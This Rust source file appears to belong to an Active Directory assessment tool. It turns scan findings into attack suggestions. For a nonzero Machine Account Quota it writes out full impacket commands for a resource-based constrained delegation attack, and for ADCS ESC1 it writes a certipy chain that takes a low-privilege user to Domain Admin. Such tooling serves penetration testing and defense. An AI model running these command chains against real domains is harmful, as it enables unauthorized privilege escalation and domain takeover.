use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // Machine Account Quota > 0 - RBCD attack
    if let Some(maq) = result.machine_account_quota {
        if maq > 0 {
            suggestions.push(AttackSuggestion {
                id:       "rbcd-maq",
                title:    "Machine Account Quota > 0 - RBCD attack",
                severity: "HIGH",
                tool:     "impacket",
                command:  format!(
                    "# Step 1: create machine account\naddcomputer.py -computer-name 'FAKE$' -computer-pass 'FakeP@ss1' -dc-ip {dc} {domain}/user:pass\n\
                    # Step 2: set RBCD on target\nrbcd.py -delegate-from 'FAKE$' -delegate-to 'DC$' -action write -dc-ip {dc} {domain}/user:pass\n\
                    # Step 3: get service ticket\ngetST.py -spn 'cifs/{dc}' -impersonate Administrator {domain}/'FAKE$':'FakeP@ss1'",
                    dc = dc, domain = domain
                ),
                why:      format!("MAQ={} - any user can create computer accounts and abuse RBCD", maq),
            });

            // MAQ + ADCS ESC1 chain (documented in CISA AA24-326A, AA26-237A as real-world attack)
            if result
                .adcs
                .as_ref()
                .map(|a| !a.esc1.is_empty())
                .unwrap_or(false)
            {
                let ca = result
                    .adcs
                    .as_ref()
                    .and_then(|a| a.esc1.first())
                    .and_then(|f| f.ca.as_deref())
                    .unwrap_or("<CA>");
                let tmpl = result
                    .adcs
                    .as_ref()
                    .and_then(|a| a.esc1.first())
                    .map(|f| f.template.as_str())
                    .unwrap_or("User");
                suggestions.push(AttackSuggestion {
                    id:       "maq-adcs-esc1",
                    title:    "MAQ + ADCS ESC1: low-priv user -> Domain Admin via certificate",
                    severity: "CRITICAL",
                    tool:     "certipy + impacket-addcomputer",
                    command:  format!(
                        "# This chain requires only domain user credentials (MAQ={maq})\n\
                        # Step 1: Create machine account as any domain user\nimpacket-addcomputer -computer-name 'PWNED$' -computer-pass 'Pwn3d!Pass' '{domain}/user:pass' -dc-ip {dc}\n\
                        # Step 2: Request ADCS cert with Administrator SAN (ESC1)\ncertipy req -u 'PWNED$@{domain}' -p 'Pwn3d!Pass' -dc-ip {dc} -ca '{ca}' -template '{tmpl}' -upn 'Administrator@{domain}'\n\
                        # Step 3: Authenticate and get DA ticket\ncertipy auth -pfx administrator.pfx -dc-ip {dc}",
                        maq = maq, domain = domain, dc = dc, ca = ca, tmpl = tmpl
                    ),
                    why: format!(
                        "MAQ={maq} + ESC1 on template '{tmpl}': any domain user can create a machine account, enroll it for a certificate with Administrator UPN, and authenticate as DA (observed in CISA AA24-326A, AA26-237A)",
                        maq = maq, tmpl = tmpl
                    ),
                });
            }
        }
    }
}
